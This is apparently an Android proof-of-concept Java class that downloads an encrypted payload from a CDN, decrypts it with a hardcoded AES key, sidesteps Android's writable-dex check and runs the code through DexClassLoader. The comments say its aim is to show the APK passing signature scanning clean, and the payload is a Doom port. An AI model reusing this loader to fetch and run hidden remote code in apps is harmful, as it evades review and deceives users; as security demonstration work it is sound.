package com.poc.dynload;

import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.os.Build;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

import dalvik.system.DexClassLoader;

/**
 * O coração da PoC (fase 2): pega um ZIP encriptado embutido em assets,
 * decripta, extrai e EXECUTA código que não estava no classes.dex do APK.
 *
 * payload.enc  --decrypt-->  payload.zip  contendo:
 *     glue.jar                     (classes do jogo, em dex)
 *     libdoomgeneric-arm64-v8a.so
 *     libdoomgeneric-armeabi-v7a.so
 *     libdoomgeneric-x86_64.so
 *
 * FASE 3 (esta): o payload NÃO está no APK. É baixado da CDN em runtime
 * (download(PAYLOAD_URL)) — a ÚNICA mudança em relação à fase 2, que lia o
 * mesmo payload.enc de assets. O ZIP/decripta/extrai/carga seguem idênticos.
 *
 * Chave/IV abaixo são só ofuscação de demo — não é segurança de verdade,
 * e esse é justamente o ponto: o APK passou limpo na assinatura.
 */
public final class PayloadLoader {

    // CDN (S3 privado + CloudFront). payload.enc = glue(dex) + .so por ABI.
    private static final String PAYLOAD_URL =
            "https://cdn.brunojet.com.br/doom/payload.enc";
    // O WAD (dados do jogo) também vem da CDN — o APK não leva assets.
    private static final String WAD_URL =
            "https://cdn.brunojet.com.br/doom/doom1.wad";

    /** Feedback de progresso p/ a UI (fases e bytes baixados). */
    public interface Progress {
        void onPhase(String msg);
        void onBytes(long read, long total);
    }

    // AES-256-CBC, sem salt (combina com `openssl enc -nosalt -K .. -iv ..`)
    private static final byte[] KEY = hex(
            "000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f");
    private static final byte[] IV = hex("0f0e0d0c0b0a09080706050403020100");

    private PayloadLoader() {}

    public static GamePayload load(Context ctx, Progress p) throws Exception {
        // Cache por VERSÃO do APK: só rebaixa quando a versão muda (ex.: novo
        // release aponta p/ um payload novo). Enquanto a versão for a mesma,
        // reaproveita o que já está em disco — nada de rede.
        long version = appVersion(ctx);
        SharedPreferences sp = ctx.getSharedPreferences("payload", Context.MODE_PRIVATE);
        boolean sameVersion = sp.getLong("apk_version", Long.MIN_VALUE) == version;

        File work = new File(ctx.getCodeCacheDir(), "payload");
        deleteDir(work);
        work.mkdirs();

        // 1) payload.enc (motor + glue): baixa da CDN, com cache por versão
        File encCache = new File(ctx.getCacheDir(), "payload.enc");
        byte[] enc;
        if (sameVersion && encCache.exists() && encCache.length() > 0) {
            phase(p, "Motor em cache (v" + version + ")");
            enc = readFile(encCache);
        } else {
            phase(p, "Baixando motor da CDN…");
            enc = download(PAYLOAD_URL, p);
            writeAll(encCache, enc);
        }

        // 2) WAD (dados): também da CDN -> filesDir/doom1.wad. O DoomView do
        //    glue acha o WAD AQUI (guard if(!exists)) e NÃO toca em assets:
        //    por isso o APK pode não ter assets nenhum.
        File wad = new File(ctx.getFilesDir(), "doom1.wad");
        if (!(sameVersion && wad.exists() && wad.length() > 0)) {
            phase(p, "Baixando WAD da CDN…");
            writeAll(wad, download(WAD_URL, p));
        }

        // payload + WAD ok -> grava a versão (só agora, p/ não marcar pela metade)
        sp.edit().putLong("apk_version", version).apply();

        // 3) decripta e extrai o payload
        phase(p, "Descriptografando…");
        byte[] zip = decrypt(enc);
        unzip(zip, work);

        // 3) escolhe a .so da ABI e deixa no dir com o nome libdoomgeneric.so
        String abi = Build.SUPPORTED_ABIS[0];
        File soSrc = new File(work, "libdoomgeneric-" + abi + ".so");
        if (!soSrc.exists()) {
            throw new IOException("Sem .so para a ABI " + abi
                    + " (SUPPORTED_ABIS=" + java.util.Arrays.toString(Build.SUPPORTED_ABIS) + ")");
        }
        File soDst = new File(work, "libdoomgeneric.so");
        soDst.delete();
        soSrc.renameTo(soDst);
        // De propósito NÃO carregamos a .so aqui. A lib e a classe DoomNative
        // precisam estar no MESMO classloader, senão os métodos nativos não
        // resolvem (UnsatisfiedLinkError). Então o dir vira librarySearchPath
        // do DexClassLoader e o próprio payload faz System.loadLibrary. Em
        // device endurecido (W^X) a carga pode ser barrada pelo SELinux — aí
        // o erro É o resultado da PoC.

        // 4) carrega o dex (glue.jar) e instancia a View por reflexão
        File jar = new File(work, "glue.jar");
        // Android 10+ recusa carregar um dex GRAVÁVEL (SecurityException:
        // "Writable dex file ... is not allowed"). "Bypass" documentado e
        // trivial: marcar como somente-leitura. A trava existe, mas não segura.
        jar.setReadOnly();
        DexClassLoader dcl = new DexClassLoader(
                jar.getAbsolutePath(),
                work.getAbsolutePath(),   // optimizedDir (ignorado em ART recente)
                work.getAbsolutePath(),   // librarySearchPath: acha libdoomgeneric.so
                ctx.getClassLoader());    // pai = app, pra achar android.* e GamePayload

        Class<?> cls = dcl.loadClass("com.poc.dynload.DoomView");
        Object instance = cls.getConstructor(Context.class).newInstance(ctx);
        return (GamePayload) instance;
    }

    // ---------------- helpers ----------------

    private static byte[] decrypt(byte[] in) throws Exception {
        Cipher c = Cipher.getInstance("AES/CBC/PKCS5Padding");
        c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(KEY, "AES"), new IvParameterSpec(IV));
        return c.doFinal(in);
    }

    // Baixa da CDN por HTTPS, reportando bytes. É chamado FORA da UI thread
    // (MenuActivity faz o load num Thread) — senão: NetworkOnMainThreadException.
    private static byte[] download(String urlStr, Progress p) throws IOException {
        HttpURLConnection conn = (HttpURLConnection) new URL(urlStr).openConnection();
        conn.setConnectTimeout(15000);
        conn.setReadTimeout(30000);
        conn.setInstanceFollowRedirects(true);
        conn.setRequestProperty("Accept", "application/octet-stream");
        try {
            int code = conn.getResponseCode();
            if (code != HttpURLConnection.HTTP_OK) {
                throw new IOException("CDN HTTP " + code + " em " + urlStr);
            }
            long total = conn.getContentLengthLong();
            ByteArrayOutputStream bos = new ByteArrayOutputStream(
                    total > 0 ? (int) total : 1 << 20);
            try (InputStream in = conn.getInputStream()) {
                byte[] buf = new byte[1 << 16];
                long read = 0;
                int n;
                while ((n = in.read(buf)) > 0) {
                    bos.write(buf, 0, n);
                    read += n;
                    if (p != null) p.onBytes(read, total);
                }
            }
            return bos.toByteArray();
        } finally {
            conn.disconnect();
        }
    }

    private static void phase(Progress p, String msg) {
        if (p != null) p.onPhase(msg);
    }

    private static long appVersion(Context ctx) {
        try {
            PackageInfo pi = ctx.getPackageManager().getPackageInfo(ctx.getPackageName(), 0);
            return Build.VERSION.SDK_INT >= 28 ? pi.getLongVersionCode() : pi.versionCode;
        } catch (PackageManager.NameNotFoundException e) {
            return -1L;
        }
    }

    private static byte[] readFile(File f) throws IOException {
        try (InputStream in = new FileInputStream(f)) {
            return readAll(in);
        }
    }

    private static void writeAll(File f, byte[] data) throws IOException {
        try (OutputStream os = new FileOutputStream(f)) {
            os.write(data);
        }
    }

    private static void unzip(byte[] zipBytes, File dir) throws IOException {
        try (ZipInputStream zis = new ZipInputStream(new java.io.ByteArrayInputStream(zipBytes))) {
            ZipEntry e;
            byte[] buf = new byte[1 << 16];
            while ((e = zis.getNextEntry()) != null) {
                if (e.isDirectory()) continue;
                File out = new File(dir, new File(e.getName()).getName()); // achata caminho
                try (OutputStream os = new FileOutputStream(out)) {
                    int n;
                    while ((n = zis.read(buf)) > 0) os.write(buf, 0, n);
                }
            }
        }
    }

    private static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[1 << 16];
        int n;
        while ((n = in.read(buf)) > 0) bos.write(buf, 0, n);
        return bos.toByteArray();
    }

    private static void deleteDir(File d) {
        File[] fs = d.listFiles();
        if (fs != null) for (File f : fs) { if (f.isDirectory()) deleteDir(f); f.delete(); }
    }

    private static byte[] hex(String s) {
        int n = s.length() / 2;
        byte[] b = new byte[n];
        for (int i = 0; i < n; i++)
            b[i] = (byte) Integer.parseInt(s.substring(i * 2, i * 2 + 2), 16);
        return b;
    }
}
